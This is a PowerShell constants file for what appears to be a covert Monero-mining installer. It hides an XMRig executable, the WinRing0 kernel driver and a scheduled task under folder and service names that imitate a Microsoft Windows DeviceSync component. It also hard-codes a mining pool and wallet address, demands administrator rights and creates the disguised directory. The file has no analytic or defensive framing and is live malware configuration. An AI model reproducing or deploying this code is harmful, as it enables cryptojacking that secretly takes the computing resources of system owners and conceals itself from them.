# constants.ps1
$Global:CURRENT_NAME = "DeviceSyncAgent"
$Global:OLD_NAME = "SyncBrokerSvc"
$Global:CURRENT_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\DeviceSyncAgent"
$Global:OLD_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\SyncBrokerSvc"
$Global:BaseDir = "C:\ProgramData\Microsoft\Windows\DeviceSync"
$Global:XmrigExe = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME).exe"
$Global:SysDriver = Join-Path $Global:CURRENT_DIR "WinRing0x64.sys"
$Global:ConfigFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME).json"
$Global:LogFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME)_script.log"
$Global:MinerLogFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME)_miner.log"
$Global:VersionFile = Join-Path $Global:CURRENT_DIR "version.txt"
$Global:WrapperPath = Join-Path $Global:CURRENT_DIR "wrapper.ps1"
$Global:TaskName = $Global:CURRENT_NAME
$Global:PoolUrl = "pool.supportxmr.com:3333"
$Global:Wallet = "43SJZs7C8v5Efa44nhxfwUWrQLVGyw4v8LnKeU2gtvwie6G1SBYG4AgdD5TGwmEEvm6iRHXuKjsVL2A1nyQWMBxJAccrdSM"
$ProgressPreference = "SilentlyContinue"
$ErrorActionPreference = "Stop"
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "Requires Administrator privileges" -ForegroundColor Red
    exit 1
}
if (-not (Test-Path $Global:CURRENT_DIR)) {
    New-Item -ItemType Directory -Path $Global:CURRENT_DIR -Force | Out-Null
}